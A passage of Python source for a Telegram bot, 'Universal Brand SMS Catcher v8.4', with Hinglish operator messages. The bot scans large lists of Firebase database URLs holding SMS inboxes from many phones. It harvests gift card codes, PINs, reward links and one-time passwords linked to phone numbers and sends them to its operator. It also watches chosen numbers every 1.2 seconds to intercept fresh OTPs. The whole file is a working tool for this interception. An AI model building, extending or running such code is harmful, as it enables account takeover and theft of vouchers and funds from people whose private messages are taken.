                f"⚡ <b>Bot Caught:</b> <code>{esc(caught_lbl)}</code>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"<code>{esc(bdy[:1200])}</code>",
                is_priority=True
            )
    except Exception:
        pass


def fast_watch_worker():
    """Dedicated 1.2-second parallel fast-lane poller for instant OTP delivery across ALL matching panels."""
    watch_pool = ThreadPoolExecutor(max_workers=24)
    while True:
        time.sleep(1.2)
        if not ENGINE_RUNNING or not FIRST_SCAN_SEEDED:
            continue
        with STATE_LOCK:
            watches = list(CONFIG.get("live_watches", []))
            latest_win = int(CONFIG.get("latest_window", 40))
        if not watches:
            continue

        targets = set()
        with STATE_LOCK:
            for w in watches:
                w_clean = re.sub(r"\D", "", str(w))
                lookup_key = w_clean[-10:] if len(w_clean) >= 10 else str(w).strip()
                for loc in PHONE_LOCATIONS.get(lookup_key, set()):
                    targets.add(loc)

        for panel_url, bucket, raw_dev_id in list(targets)[:80]:
            watch_pool.submit(_poll_single_watch_target, panel_url, bucket, raw_dev_id, latest_win, watches)


def scanner_worker():
    global ENGINE_RUNNING, FIRST_SCAN_SEEDED, CURRENT_ACTION, LAST_CYCLE_SEC, SCAN_COUNT
    while True:
        if not ENGINE_RUNNING:
            CURRENT_ACTION = "Stopped (Press ▶️ Start Catcher)"
            time.sleep(1.5)
            continue

        send_8h_rewards_digest(ADMIN_CHAT_ID, force=False)

        # Periodic cloud backup sync every 15 minutes even when idle
        if (time.time() - LAST_CLOUD_SYNC_EP) >= CLOUD_SYNC_INTERVAL_SEC:
            save_state()

        if not in_schedule_window():
            with STATE_LOCK:
                s_st = int(CONFIG.get("sched_start", 14))
                s_en = int(CONFIG.get("sched_end", 22))
            CURRENT_ACTION = f"Sleeping (Active {s_st:02d}:00–{s_en:02d}:00 IST)"
            time.sleep(10)
            continue

        with STATE_LOCK:
            panels = list(CONFIG.get("panels", []))
            threads = int(CONFIG.get("threads", 85))
            min_sms = int(CONFIG.get("min_sms", 1))
            latest_win = int(CONFIG.get("latest_window", 40))
            watches = list(CONFIG.get("live_watches", []))

        if not panels:
            CURRENT_ACTION = "No Panels Added (Use Add Firebase Address or fb.txt)"
            time.sleep(3)
            continue

        SCAN_COUNT += 1
        t_start = time.time()
        done_p = 0
        total_p = len(panels)
        CURRENT_ACTION = f"Scanning Cycle #{SCAN_COUNT} (0/{total_p} panels)..."

        batch_hits = []
        batch_watches = []

        max_w = max(1, min(threads, total_p))
        with ThreadPoolExecutor(max_workers=max_w) as ex:
            futs = {
                ex.submit(scan_single_panel, idx, url, min_sms, latest_win, watches): idx
                for idx, url in enumerate(panels)
            }
            for fut in as_completed(futs):
                done_p += 1
                if done_p % 150 == 0 or done_p == total_p:
                    CURRENT_ACTION = f"Scanning Cycle #{SCAN_COUNT} ({done_p}/{total_p} panels)..."
                try:
                    _, h_list, w_list = fut.result()
                    batch_hits.extend(h_list)
                    batch_watches.extend(w_list)
                except Exception:
                    pass

        LAST_CYCLE_SEC = time.time() - t_start

        if not FIRST_SCAN_SEEDED:
            FIRST_SCAN_SEEDED = True
            save_state()
            real_n = sum(1 for v in KNOWN_DEVICES.values() if v.get("real"))
            on_n = sum(1 for v in KNOWN_DEVICES.values() if -120 <= (time.time() - v.get("last_active", 0.0)) <= ONLINE_WINDOW_SEC)
            blk_3h = sum(1 for p in panels if PANEL_SKIP_UNTIL.get(p, {}).get("until", 0) > time.time())
            CURRENT_ACTION = f"Baseline Ready ({LAST_CYCLE_SEC:.1f}s) - Watching Live..."
            send_tg(
                ADMIN_CHAT_ID,
                f"✅ <b>Baseline Scan Complete (v8.4)!</b>\n"
                f"⏱️ <b>Scan Speed:</b> <code>{LAST_CYCLE_SEC:.1f}s</code> | 🧠 <b>RAM:</b> <code>{get_ram_mb():.1f} MB</code>\n"
                f"📱 <b>Unique Devices:</b> <code>{len(KNOWN_DEVICES)}</code> (🟢 Live On: <code>{on_n}</code> | 📞 Nums: <code>{real_n}</code>)\n"
                f"🔥 <b>Active Panels:</b> <code>{len(panels) - blk_3h}</code> | 🧊 <b>3h-Blocked:</b> <code>{blk_3h}</code>\n"
                f"🛡️ Last 40 SMS &amp; <code>{len(SEEN_REWARD_CODE_SET)}</code> existing codes snapshotted—ab sirf <b>naye live SMS</b> aayenge!",
                main_keyboard(),
                is_priority=True
            )
        else:
            batch_hits.sort(key=lambda item: item[0])
            for tier, is_prio, sender, phs_list, dev_sh, raw_did, p_url, amt, payloads, pin_val, links, full_body, sms_rec_lbl, caught_lbl, cat_lbl in batch_hits:
                ph_disp = (" / ".join(phs_list) + (f" (ID:{dev_sh})" if dev_sh else "")) if phs_list else f"ID:{raw_did[:12]}"
                with STATE_LOCK:
                    CONFIG["stats"]["caught"] = CONFIG["stats"].get("caught", 0) + 1
                    if is_prio:
                        CONFIG["stats"]["priority_caught"] = CONFIG["stats"].get("priority_caught", 0) + 1
                    else:
                        t_key = f"t{tier}"
                        CONFIG["stats"][t_key] = CONFIG["stats"].get(t_key, 0) + 1
                    site_key = sender.split("-")[1] if "-" in sender else sender
                    sh_map = CONFIG.setdefault("site_hits", {})
                    sh_map[site_key] = sh_map.get(site_key, 0) + 1

                    CONFIG.setdefault("recent_rewards_8h", []).append({
                        "ep": time.time(),
                        "phone": ph_disp,
                        "sender": sender,
                        "code": ", ".join(payloads) + (f" | PIN: {pin_val}" if pin_val else ""),
                        "value": f"₹{amt:g}" if amt is not None else "N/A",
                        "sms_dt": sms_rec_lbl,
                        "caught_dt": caught_lbl,
                        "link": links[0] if links else "-"
                    })

                alert_msg = format_tier_alert(
                    tier, sender, phs_list, dev_sh, raw_did, p_url, amt, payloads, pin_val, links, full_body, sms_rec_lbl, caught_lbl, cat_lbl
                )
                send_tg(ADMIN_CHAT_ID, alert_msg, is_priority=(is_prio or tier <= 1))

            for w_term, sender, phs_list, dev_sh, raw_did, p_url, full_body, sms_rec_lbl, caught_lbl in batch_watches:
                mob_w = format_mobile_lines(phs_list, dev_sh, raw_did).rstrip("\n")
                otp_nums = OTP_CODE_RE.findall(full_body)
                otp_blocks = ", ".join(f"<code>{esc(o)}</code>" for o in otp_nums[:3])
                otp_badge = f"🔑 <b>OTP/Code:</b> {otp_blocks}\n" if otp_nums else ""
                short_p = p_url.replace("https://", "").split(".")[0]
                send_tg(
                    ADMIN_CHAT_ID,
                    f"⚡📩 <b>INSTANT OTP / LIVE SMS MATCH!</b> (<code>{esc(w_term)}</code>)\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"🏷️ <b>Sender:</b> <code>{esc(sender or 'UNKNOWN')}</code>\n"
                    f"{mob_w} | 📡 <code>{esc(short_p)}</code>\n"
                    f"{otp_badge}"
                    f"📩 <b>SMS Date/Time:</b> <code>{esc(sms_rec_lbl)}</code>\n"
                    f"⚡ <b>Bot Caught:</b> <code>{esc(caught_lbl)}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"<code>{esc(full_body[:1200])}</code>",
                    is_priority=True
                )

            if batch_hits or batch_watches:
                save_state()

            if len(KNOWN_DEVICES) > MAX_TRACKED_DEVICES:
                for old_k in list(KNOWN_DEVICES.keys())[:len(KNOWN_DEVICES) - MAX_TRACKED_DEVICES]:
                    KNOWN_DEVICES.pop(old_k, None)
            if len(PANEL_DEV_WATERMARK) > MAX_PANEL_DEV_KEYS:
                PANEL_DEV_WATERMARK.clear()
            if len(ID_TO_PHONES_CACHE) > MAX_ID_CACHE:
                ID_TO_PHONES_CACHE.clear()
            gc.collect()

            CURRENT_ACTION = f"Watching Live (Cycle #{SCAN_COUNT} done in {LAST_CYCLE_SEC:.1f}s)"
            time.sleep(1.0)


# ==============================================================================
# 8. TELEGRAM COMMAND & MENU HANDLER
# ==============================================================================
def clear_all_watches(chat_id):
    USER_INPUT_MODE.pop(chat_id, None)
    with STATE_LOCK:
        CONFIG["live_watches"] = []
    SEEDED_WATCH_DEVS.clear()
    WATCH_RATE_TRACKER.clear()
    save_state()
    send_tg(chat_id, "🔕 <b>All Live Watches Cleared!</b>", main_keyboard(), is_priority=True)


def handle_message(msg):
    global ADMIN_CHAT_ID, ENGINE_RUNNING, FIRST_SCAN_SEEDED
    chat_id = str(msg.get("chat", {}).get("id", ""))
    if not chat_id:
        return
    if not ADMIN_CHAT_ID:
        ADMIN_CHAT_ID = chat_id
    elif chat_id != ADMIN_CHAT_ID:
        return

    doc = msg.get("document")
    if doc and str(doc.get("file_name", "")).lower().endswith(".txt"):
        try:
            fi = HTTP.get(f"{TG_API}/getFile?file_id={doc['file_id']}", timeout=10).json()
            fpath = fi["result"]["file_path"]
            raw = HTTP.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fpath}", timeout=15).text
            added = 0
            with STATE_LOCK:
                for m_u in re.findall(r"https?://[a-zA-Z0-9._-]+firebaseio\.com", raw):
                    nu = normalize_fb_url(m_u)
                    if nu and nu not in CONFIG["panels"]:
                        CONFIG["panels"].append(nu)
                        added += 1
                tot = len(CONFIG["panels"])
            save_state()
            send_tg(chat_id, f"✅ <b>{added} Panels Added!</b> Total: <code>{tot}</code>", main_keyboard(), is_priority=True)
        except Exception as e:
            send_tg(chat_id, f"❌ File upload error: <code>{esc(e)}</code>", main_keyboard())
        return

    txt = (msg.get("text") or "").strip()
    if not txt:
        return
    up = txt.upper()

    # Instant priority clear watch command (works even if in input mode)
    if txt == "🔕 Clear Watch" or up == "CLEAR_WATCH":
        clear_all_watches(chat_id)
        return

    if txt in ALL_MENU_BUTTONS or txt.startswith("/"):
        USER_INPUT_MODE.pop(chat_id, None)

    mode = USER_INPUT_MODE.get(chat_id)
    if mode:
        # Handle inline sub-commands inside LIVE_WATCH mode BEFORE treating txt as a watch target!
        if mode == "LIVE_WATCH" and up in ("WATCH_SAMPLE", "WATCH_OTP_ONLY", "WATCH_RECENT", "WATCH_ALL"):
            USER_INPUT_MODE.pop(chat_id, None)
        else:
            USER_INPUT_MODE.pop(chat_id, None)
            if mode == "TRAIN_ALLOW":
                with STATE_LOCK:
                    CONFIG["allow_samples"].append(txt[:400])
                save_state()
                send_tg(
                    chat_id,
                    f"💎 <b>Priority Sample Trained (ALLOW)!</b>\n"
                    f"🔍 <b>Pattern:</b> <code>{esc(normalize_sms_template(txt)[:240])}</code>\n"
                    f"✅ Hard DLT Gate + Anti-Spoof ke saath milte-julte naye codes sabse pehle aayenge.",
                    main_keyboard(),
                    is_priority=True
                )
                return
            elif mode == "TRAIN_BLOCK":
                with STATE_LOCK:
                    CONFIG["block_samples"].append(txt[:400])
                save_state()
                send_tg(chat_id, "🚫 <b>Sample Trained (BLOCK)!</b>", main_keyboard(), is_priority=True)
                return
            elif mode == "WATCH_SAMPLE":
                with STATE_LOCK:
                    CONFIG.setdefault("watch_samples", []).append(txt[:300])
                    CONFIG["watch_mode"] = "SAMPLE"
                save_state()
                send_tg(
                    chat_id,
                    f"🔑 <b>OTP Watch Sample Saved (Strict Sample-Only Mode Active)!</b>\n"
                    f"🔍 <b>Pattern:</b> <code>{esc(normalize_sms_template(txt)[:220])}</code>\n"
                    f"⚡ Ab <b>sirf</b> is format ke OTPs hi aayenge—koi faltu OTP flood nahi hoga.",
                    main_keyboard(),
                    is_priority=True
                )
                return
            elif mode == "ADD_PANELS":
                added = 0
                with STATE_LOCK:
                    for m_u in re.findall(r"https?://[a-zA-Z0-9._-]+firebaseio\.com", txt):
                        nu = normalize_fb_url(m_u)
                        if nu and nu not in CONFIG["panels"]:
                            CONFIG["panels"].append(nu)
                            added += 1
                    tot = len(CONFIG["panels"])
                save_state()
                send_tg(chat_id, f"✅ <b>{added} Panels Added!</b> Total: <code>{tot}</code>", settings_keyboard(), is_priority=True)
                return
            elif mode == "SET_CLOUD_URL":
                nu = normalize_fb_url(txt)
                with STATE_LOCK:
                    CONFIG["cloud_url"] = nu
                save_state()
                send_tg(chat_id, f"☁️ <b>Cloud Backup URL Saved &amp; Synced:</b>\n<code>{esc(nu)}</code>\nSync Status: <code>{esc(LAST_CLOUD_SYNC)}</code>", settings_keyboard(), is_priority=True)
                return
            elif mode == "LIVE_WATCH":
                with STATE_LOCK:
                    if txt not in CONFIG["live_watches"]:
                        CONFIG["live_watches"].append(txt)
                    w_m = CONFIG.get("watch_mode", "SAMPLE")
                seed_watch_number_existing_sms(txt)
                save_state()
                send_tg(
                    chat_id,
                    f"⚡👀 <b>1.2s Instant OTP Watch Active:</b> <code>{esc(txt)}</code>\n"
                    f"🛡️ <b>Mode:</b> <code>{w_m}</code> | Purana inbox seed ho chuka hai—sirf naye live OTPs aayenge.",
                    main_keyboard(),
                    is_priority=True
                )
                return

    if txt in ("/start", "📊 Live Stats", "🔙 Back to Main"):
        send_tg(chat_id, build_stats_text(), main_keyboard(), is_priority=True)
    elif txt == "▶️ Start Catcher":
        if ENGINE_RUNNING:
            send_tg(
                chat_id,
                f"✅ <b>Catcher pehle se RUNNING hai!</b>\n🔄 <code>{esc(CURRENT_ACTION)}</code>",
                main_keyboard(),
                is_priority=True
            )
        else:
            ENGINE_RUNNING = True
            send_tg(chat_id, "🚀 <b>Catcher Started!</b> Pehle baseline scan mein har device ke last 40 SMS seed hokar result aayega...", main_keyboard(), is_priority=True)
    elif txt == "🛑 Stop Catcher":
        ENGINE_RUNNING = False
        send_tg(chat_id, "🛑 <b>Catcher Stopped.</b>", main_keyboard(), is_priority=True)
    elif txt == "📈 Top Reward Sites":
        with STATE_LOCK:
            sh = dict(CONFIG.get("site_hits", {}))
        if not sh:
            send_tg(chat_id, "📈 Abhi tak koi reward site record nahi hui hai.", main_keyboard(), is_priority=True)
        else:
            top_list = sorted(sh.items(), key=lambda x: x[1], reverse=True)[:15]
            lines = [f"{i}. <b>{esc(k)}</b> — <code>{v}</code> hits" for i, (k, v) in enumerate(top_list, 1)]
            send_tg(chat_id, "📈 <b>Top Reward Brands / Sites:</b>\n━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines), main_keyboard(), is_priority=True)
    elif txt.startswith("🖥️ Mode:"):
        with STATE_LOCK:
            cur_m = CONFIG.get("run_mode", "GITHUB")
            if cur_m == "GITHUB":
                CONFIG["run_mode"] = "RENDER"
                CONFIG["threads"] = 25
            else:
                CONFIG["run_mode"] = "GITHUB"
                CONFIG["threads"] = 85
            new_m = CONFIG["run_mode"]
            new_th = CONFIG["threads"]
        save_state()
        send_tg(chat_id, f"🖥️ <b>Mode Switched to {new_m}</b> (Threads: <code>{new_th}</code> | RAM: <code>{get_ram_mb():.1f} MB</code>)", main_keyboard(), is_priority=True)
    elif txt == "🧪 Train Sample":
        with STATE_LOCK:
            a_list = list(CONFIG.get("allow_samples", []))
            b_list = list(CONFIG.get("block_samples", []))
            ws_list = list(CONFIG.get("watch_samples", []))
        a_preview = "\n".join(f"  {i}. <code>{esc(normalize_sms_template(s)[:75])}</code>" for i, s in enumerate(a_list[-5:], 1)) or "  <i>None</i>"
        send_tg(
            chat_id,
            f"🧪 <b>Train Sample Menu (Strict DLT Protected):</b>\n"
            f"✅ <b>Reward Allow Patterns ({len(a_list)}):</b>\n{a_preview}\n"
            f"🔑 <b>OTP Watch Patterns:</b> <code>{len(ws_list)}</code> | 🚫 <b>Block Patterns:</b> <code>{len(b_list)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"• <code>TRAIN_ALLOW</code> — Naya offer/gift SMS paste karein\n"
            f"• <code>WATCH_SAMPLE</code> — Sample OTP SMS paste karein (Woohoo / Vijay Sales)\n"
            f"• <code>TRAIN_BLOCK</code> — Fake/spam SMS format block sikhayein\n"
            f"• <code>CLEAR_SAMPLES</code> — Saare trained samples clear karein",
            main_keyboard(),
            is_priority=True
        )
    elif up == "TRAIN_ALLOW":
        USER_INPUT_MODE[chat_id] = "TRAIN_ALLOW"
        send_tg(chat_id, "💎 <b>Apna sample Gift Card / Voucher / Credit SMS paste karein:</b>", is_priority=True)
    elif up == "TRAIN_BLOCK":
        USER_INPUT_MODE[chat_id] = "TRAIN_BLOCK"
        send_tg(chat_id, "🚫 <b>Woh Spam SMS paste karein</b> jise block karwana hai:", is_priority=True)
    elif up == "WATCH_SAMPLE":
        USER_INPUT_MODE[chat_id] = "WATCH_SAMPLE"
        send_tg(chat_id, "🔑 <b>Apna sample OTP SMS paste karein</b> (jaise <code>[#] 758499 is your Woohoo verification code...</code>):", is_priority=True)
    elif up == "CLEAR_SAMPLES":
        with STATE_LOCK:
            CONFIG["allow_samples"] = []
            CONFIG["block_samples"] = []
        save_state()
        send_tg(chat_id, "🗑️ <b>Trained Samples cleared.</b>", main_keyboard(), is_priority=True)
    elif txt == "⭐ VIP Senders":
        with STATE_LOCK:
            vips = ", ".join(CONFIG.get("vip_senders", []))
        send_tg(chat_id, f"⭐ <b>VIP DLT Senders:</b>\n<code>{esc(vips)}</code>\n\n• <code>ADDVIP BRAND</code> | <code>DELVIP BRAND</code>", main_keyboard(), is_priority=True)
    elif txt == "📩 Live SMS / OTP Watch":
        USER_INPUT_MODE[chat_id] = "LIVE_WATCH"
        with STATE_LOCK:
            cur_w = ", ".join(CONFIG.get("live_watches", [])) or "None"
            w_mode = CONFIG.get("watch_mode", "SAMPLE")
            ws_cnt = len(CONFIG.get("watch_samples", []))
        mode_desc = "Strict Sample-Only (Zero Junk Flood)" if w_mode == "SAMPLE" else "Post-Watch New SMS (Max 5/min)"
        send_tg(
            chat_id,
            f"⚡📩 <b>Instant OTP Watch (1.2s Fast-Lane):</b>\n"
            f"• <b>Active Watch:</b> <code>{esc(cur_w)}</code>\n"
            f"• <b>Filter Mode:</b> <code>{mode_desc}</code> | <b>OTP Samples:</b> <code>{ws_cnt}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👉 Abhi <b>10-digit Mobile Number / Brand</b> bhejein watch start karne ke liye:\n"
            f"• <code>WATCH_SAMPLE</code> — Naya sample OTP format sikhayein\n"
            f"• <code>WATCH_OTP_ONLY</code> — Sirf trained OTP samples mode\n"
            f"• <code>WATCH_RECENT</code> — Watch ke baad ke naye SMS mode (Max 5/min)\n"
            f"• <b>🔕 Clear Watch</b> — Sabhi watches 1 tap mein band karein",
            main_keyboard(),
            is_priority=True
        )
    elif up == "WATCH_OTP_ONLY":
        with STATE_LOCK:
            CONFIG["watch_mode"] = "SAMPLE"
        save_state()
        send_tg(chat_id, "🛡️ <b>Watch Mode: Strict Sample-Only (Zero Junk) ✅</b>", main_keyboard(), is_priority=True)
    elif up in ("WATCH_RECENT", "WATCH_ALL"):
        with STATE_LOCK:
            CONFIG["watch_mode"] = "RECENT"
        save_state()
        send_tg(chat_id, "📩 <b>Watch Mode: Post-Watch New SMS (Max 5/min Cap) ✅</b>", main_keyboard(), is_priority=True)
    elif txt == "📜 Snipe & Block Logs":
        with STATE_LOCK:
            logs = list(BLOCK_LOGS)[-15:]
        if not logs:
            send_tg(chat_id, "📜 Koi minor-miss block log nahi hai.", main_keyboard(), is_priority=True)
        else:
            lines = [
                f"[{x['time']}] 🚫 <b>{esc(x['sender'])}</b> | 📱 <code>{esc(x.get('phone',''))}</code>\n"
                f"   ↳ <i>{esc(x['reason'])}</i>: {esc(x['body'])}"
                for x in reversed(logs)
            ]
            send_tg(chat_id, "📜 <b>Minor-Miss Blocked Rewards (With Mobile No):</b>\n━━━━━━━━━━━━━━━━━━━━\n" + "\n\n".join(lines)[:3700], main_keyboard(), is_priority=True)
    elif txt == "⚙️ Settings":
        with STATE_LOCK:
            c = dict(CONFIG)
        send_tg(
            chat_id,
            f"⚙️ <b>Settings Menu:</b>\n"
            f"• Threads: <code>{c['threads']}</code> | Latest SMS: <code>{c['latest_window']}</code> | MinVal: <code>₹{c['min_val']:g}</code>\n"
            f"• Commands: <code>EXPORT_8H</code> | <code>SCHEDULE 14 22</code> | <code>SCHEDULE OFF</code> | <code>THREADS 85</code> | <code>LATEST 40</code> | <code>MINVAL 10</code>",
            settings_keyboard(),
            is_priority=True
        )
    elif up == "EXPORT_8H":
        send_8h_rewards_digest(chat_id, force=True)
    elif txt in ("🔥 Add Firebase Address", "ADDPANELS") or up == "ADDPANELS":
        USER_INPUT_MODE[chat_id] = "ADD_PANELS"
        send_tg(chat_id, "🔥 Firebase URLs paste karein ya <code>fb.txt</code> upload karein:", settings_keyboard(), is_priority=True)
    elif txt == "☁️ Set Cloud URL":
        USER_INPUT_MODE[chat_id] = "SET_CLOUD_URL"
        send_tg(chat_id, "☁️ Apna Cloud Backup Firebase URL bhejein:", settings_keyboard(), is_priority=True)
    elif txt == "⏰ Schedule ON/OFF":
        with STATE_LOCK:
            CONFIG["sched_on"] = not bool(CONFIG.get("sched_on", False))
            s_on = CONFIG["sched_on"]
            s_st = CONFIG["sched_start"]
            s_en = CONFIG["sched_end"]
        save_state()
        lbl = f"ON ({int(s_st):02d}:00–{int(s_en):02d}:00 IST)" if s_on else "OFF (24/7 Active)"
        send_tg(chat_id, f"⏰ <b>Schedule: {lbl} ✅</b>", settings_keyboard(), is_priority=True)
    elif txt == "🚫 Blocked Senders":
        with STATE_LOCK:
            blks = ", ".join(CONFIG.get("blocked_senders", []))
        send_tg(
            chat_id,
            f"🚫 <b>Blocked Senders:</b>\n<code>{esc(blks)}</code>\n\n• Block: <code>BLOCK BRAND</code> | Unblock: <code>UNBLOCK BRAND</code>",
            settings_keyboard(),
            is_priority=True
        )
    elif txt == "📦 Backup & Export":
        save_state()
        send_8h_rewards_digest(chat_id, force=True)
        try:
            with open(STATE_FILE, "rb") as doc_f:
                HTTP.post(
                    f"{TG_API}/sendDocument",
                    data={"chat_id": chat_id, "caption": f"📦 Full Config Backup ({ist_str()}) | Cloud: {LAST_CLOUD_SYNC}"},
                    files={"document": (STATE_FILE, doc_f)},
                    timeout=15
                )
        except Exception as e:
            send_tg(chat_id, f"❌ Backup error: <code>{esc(e)}</code>", settings_keyboard())
    elif up in ("SCHEDULE OFF", "SCHEDULE ON") or up.startswith("SCHEDULE "):
        parts = up.split()
        with STATE_LOCK:
            if "OFF" in parts:
                CONFIG["sched_on"] = False
            elif "ON" in parts and len(parts) == 2:
                CONFIG["sched_on"] = True
            elif len(parts) >= 3 and parts[1].isdigit() and parts[2].isdigit():
                CONFIG["sched_start"] = int(parts[1]) % 24
                CONFIG["sched_end"] = int(parts[2]) % 24
                CONFIG["sched_on"] = False if "OFF" in parts else True
            s_on = CONFIG["sched_on"]
            s_st = CONFIG["sched_start"]
            s_en = CONFIG["sched_end"]
        save_state()
        lbl = f"ON ({int(s_st):02d}:00–{int(s_en):02d}:00 IST)" if s_on else "OFF (24/7 Active)"
        send_tg(chat_id, f"⏰ <b>Schedule: {lbl} ✅</b>", main_keyboard(), is_priority=True)
    elif up.startswith("THREADS "):
        val = int(re.sub(r"\D", "", up) or 85)
        with STATE_LOCK:
            CONFIG["threads"] = max(10, min(160, val))
        save_state()
        send_tg(chat_id, f"✅ Threads: <code>{CONFIG['threads']}</code>", main_keyboard(), is_priority=True)
    elif up.startswith("LATEST "):
        val = int(re.sub(r"\D", "", up) or 40)
        with STATE_LOCK:
            CONFIG["latest_window"] = max(10, min(60, val))
        save_state()
        send_tg(chat_id, f"✅ Latest SMS/dev: <code>{CONFIG['latest_window']}</code>", main_keyboard(), is_priority=True)
    elif up.startswith("MINVAL "):
        val = float(re.sub(r"[^\d.]", "", up) or 10)
        with STATE_LOCK:
            CONFIG["min_val"] = val
        save_state()
        send_tg(chat_id, f"✅ Min Value: <code>₹{val:g}</code>", main_keyboard(), is_priority=True)
    elif up.startswith("ADDVIP "):
        b = normalize_brand_token(up.replace("ADDVIP ", "", 1))
        if b:
            with STATE_LOCK:
                if b not in CONFIG["vip_senders"]:
                    CONFIG["vip_senders"].append(b)
                if b in CONFIG["blocked_senders"]:
                    CONFIG["blocked_senders"].remove(b)
            save_state()
            send_tg(chat_id, f"⭐ <b>{b}</b> VIP mein add ho gaya.", main_keyboard(), is_priority=True)
    elif up.startswith("DELVIP "):
        b = normalize_brand_token(up.replace("DELVIP ", "", 1))
        with STATE_LOCK:
            if b in CONFIG["vip_senders"]:
                CONFIG["vip_senders"].remove(b)
        save_state()
        send_tg(chat_id, f"🗑️ <b>{b}</b> VIP se hat gaya.", main_keyboard(), is_priority=True)
    elif up.startswith("BLOCK "):
        b = normalize_brand_token(up.replace("BLOCK ", "", 1))
        if b:
            with STATE_LOCK:
                if b not in CONFIG["blocked_senders"]:
                    CONFIG["blocked_senders"].append(b)
            save_state()
            send_tg(chat_id, f"🚫 <b>{b}</b> block ho gaya.", settings_keyboard(), is_priority=True)
    elif up.startswith("UNBLOCK "):
        b = normalize_brand_token(up.replace("UNBLOCK ", "", 1))
        with STATE_LOCK:
            if b in CONFIG["blocked_senders"]:
                CONFIG["blocked_senders"].remove(b)
        save_state()
        send_tg(chat_id, f"✅ <b>{b}</b> unblock ho gaya.", settings_keyboard(), is_priority=True)
    elif txt == "🔄 Reset Caches" or up == "RESET_CACHE":
        KNOWN_DEVICES.clear()
        PANEL_DEV_WATERMARK.clear()
        ID_TO_PHONES_CACHE.clear()
        PHONE_LOCATIONS.clear()
        PANEL_ETAGS.clear()
        SEEN_MSG_HASHES.clear()
        SEEN_MSG_HASH_SET.clear()
        WATCH_SEEN_HASHES.clear()
        WATCH_SEEN_SET.clear()
        SEEDED_WATCH_DEVS.clear()
        PANEL_SKIP_UNTIL.clear()
        SEEDED_PANELS.clear()
        FIRST_SCAN_SEEDED = False
        gc.collect()
        send_tg(chat_id, "🔄 <b>Caches &amp; 3h Blocks Reset!</b> (Seen Reward Codes preserved; agla scan 40-SMS baseline snapshot lega)", main_keyboard(), is_priority=True)


def poll_telegram():
    offset = 0
    while True:
        try:
            r = HTTP.get(f"{TG_API}/getUpdates", params={"offset": offset, "timeout": 25}, timeout=30)
            if r.status_code == 200:
                for upd in r.json().get("result", []):
                    offset = upd["update_id"] + 1
                    if "message" in upd:
                        handle_message(upd["message"])
        except Exception:
            time.sleep(2)


if __name__ == "__main__":
    acquire_single_instance_lock()
    load_state()
    threading.Thread(target=scanner_worker, daemon=True).start()
    threading.Thread(target=fast_watch_worker, daemon=True).start()
    if ADMIN_CHAT_ID:
        send_tg(
            ADMIN_CHAT_ID,
            f"🤖 <b>Universal Brand SMS Catcher v8.4 Ready!</b>\n"
            f"🔥 Panels Loaded: <code>{len(CONFIG.get('panels', []))}</code> | ☁️ Cloud: <code>{esc(LAST_CLOUD_SYNC)}</code>\n"
            f"👉 Scan shuru karne ke liye <b>▶️ Start Catcher</b> dabayein.",
            main_keyboard(),
            is_priority=True
        )
    poll_telegram()
